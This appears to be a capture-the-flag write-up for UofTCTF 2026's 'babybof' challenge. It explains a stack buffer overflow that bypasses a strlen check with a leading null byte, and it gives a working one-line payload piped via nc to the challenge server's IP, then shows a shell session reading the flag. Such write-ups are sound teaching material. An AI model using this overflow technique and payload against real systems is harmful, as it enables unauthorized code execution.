# [Babybof] - Write-up

---
**Catégorie :** Pwn
**Link :** https://github.com/UofTCTF/uoftctf-2026-chals-public/tree/main/babybof

---

<br>

## Introduction
```
People said gets is not safe, but I think I figured out how to make it safe.
```

<br>

## Overview
The goal of this forensics challenge was to find and exploit a Buffer Overflow

<br>

## Analysis

Based on the Hex-Rays decompiler (https://dogbolt.org/), the stack layout for the main function is:

- **char s[8]**: Located at rbp-0x10 (16 bytes before the Saved RBP).
- **__int64 v5**: Located at rbp-0x8 (8 bytes before the Saved RBP).

To overwrite the Return Address (RIP), we must provide:

- **16 bytes** to fill the buffer s and variable v5.
- **8 bytes** to overwrite the Saved RBP.
- **Total padding = 24 bytes** before the RIP.

<br>

## Exploitation Strategy
The strlen Bypass: strlen counts characters until it hits a null byte (\x00). By starting our payload with \x00, strlen returns 0, bypassing the "Thats suspicious" check.

The Target Address: We use 0x4011fb (inside the win function). Jumping here instead of the very beginning (0x4011f6) skips the push rbp instruction. This ensures the stack is 16-byte aligned, which is required by system() in modern GLIBC versions.

Interactivity: We use the ( ... ; cat) trick to keep the standard input open so we can interact with the shell after the exploit triggers.

<br>

## Exploit
Run the following command in the terminal:


```Bash
(python3 -c 'import sys; sys.stdout.buffer.write(b"\x00"*24 + b"\xfb\x11\x40\x00\x00\x00\x00\x00")'; cat) | nc 34.48.173.44 5000
```

Payload Breakdown:

<b>b"\x00"*24</b>: 24 null bytes. The first byte tricks strlen, the rest fills the gap to the return address.

**b"\xfb\x11\x40\x00\x00\x00\x00\x00"**: The address 0x4011fb in Little-Endian format.

**nc 34.48.173.44 5000**: Connects to the remote server.

<br>

## Getting the Flag
Once executed, the server will say "Hi, !". And we can get the flag :tada:

:triangular_flag_on_post:
```Bash
$ (python3 -c ... ; cat) | nc 34.48.173.44 5000
What is your name: 
Hi, !
cat flag.txt
uoftctf{i7s_n0_surpris3_7h47_s7rl3n_s70ps_47_null}
```
:triangular_flag_on_post: